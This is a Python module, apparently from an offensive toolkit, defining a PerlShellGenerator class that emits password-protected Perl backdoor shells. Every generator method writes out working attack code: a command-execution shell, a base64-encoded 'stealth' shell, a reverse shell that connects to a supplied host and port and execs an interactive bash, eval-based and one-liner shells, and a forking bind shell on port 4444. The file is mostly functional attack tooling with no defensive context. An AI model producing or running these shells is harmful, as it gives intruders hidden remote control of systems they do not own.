"""
Perl Shell Generator Module

Generates obfuscated Perl shells for Unix/Linux systems.
Perl is available on virtually all Unix systems and many Windows systems.
"""

import base64
import hashlib
import random

from .base_generator import BaseShellGenerator


class PerlShellGenerator(BaseShellGenerator):
    """Generate obfuscated Perl shell scripts."""

    def __init__(self, password: str, obfuscation_level: int = 2):
        super().__init__(password, obfuscation_level)

    def get_language_name(self) -> str:
        return "Perl"

    def get_file_extension(self) -> str:
        return ".pl"

    def generate_basic_shell(self) -> str:
        """Generate a basic Perl command execution shell."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        shell = f"""#!/usr/bin/perl
use Digest::MD5 qw(md5_hex);
use strict;
use warnings;

die "Unauthorized" unless md5_hex($ARGV[0]) eq "{pass_hash}";

while(<STDIN>) {{
    chomp;
    print `$_`;
}}
"""
        return shell

    def generate_stealth_shell(self) -> str:
        """Generate stealthier Perl shell with socket support."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()

        shell = f"""#!/usr/bin/perl
use Digest::SHA qw(sha256_hex);
use Socket;
use MIME::Base64;

die unless sha256_hex($ARGV[0]) eq "{pass_hash}";

while(<STDIN>) {{
    chomp;
    my $cmd = decode_base64($_);
    my $result = `$cmd 2>&1`;
    print encode_base64($result);
}}
"""
        return shell

    def generate_advanced_shell(self) -> str:
        """Generate advanced Perl reverse shell."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()

        shell = (
            '''#!/usr/bin/perl
use Digest::SHA qw(sha256_hex);
use Socket;
use strict;

die unless sha256_hex($ARGV[0]) eq "'''
            + pass_hash
            + """";

my $target = $ARGV[1] || die "Usage: $0 <password> <target> <port>";
my $port = $ARGV[2] || die "Usage: $0 <password> <target> <port>";

socket(S, PF_INET, SOCK_STREAM, getprotobyname('tcp'));
connect(S, sockaddr_in($port, inet_aton($target))) or die;

open(STDIN, ">&S");
open(STDOUT, ">&S");
open(STDERR, ">&S");

exec('/bin/bash -i');
"""
        )
        return shell

    def generate_eval_shell(self) -> str:
        """Generate eval-based Perl shell."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        shell = f"""#!/usr/bin/perl
use Digest::MD5 qw(md5_hex);
die unless md5_hex($ARGV[0]) eq "{pass_hash}";
eval($ARGV[1]);
"""
        return shell

    def generate_oneliner(self) -> str:
        """Generate a one-liner Perl shell."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        return f"""#!/usr/bin/perl
use Digest::MD5 qw(md5_hex);md5_hex($ARGV[0])eq"{pass_hash}"&&eval($ARGV[1])
"""

    def generate_bind_shell(self, port: int = 4444) -> str:
        """Generate Perl bind shell."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()

        shell = f"""#!/usr/bin/perl
use Digest::SHA qw(sha256_hex);
use Socket;

die unless sha256_hex($ARGV[0]) eq "{pass_hash}";

my $port = $ARGV[1] || {port};

socket(S, PF_INET, SOCK_STREAM, getprotobyname('tcp'));
setsockopt(S, SOL_SOCKET, SO_REUSEADDR, 1);
bind(S, sockaddr_in($port, INADDR_ANY));
listen(S, 10);

while(1) {{
    accept(C, S);
    unless(fork) {{
        open(STDIN, ">&C");
        open(STDOUT, ">&C");
        open(STDERR, ">&C");
        exec('/bin/bash -i');
    }}
    close(C);
}}
"""
        return shell
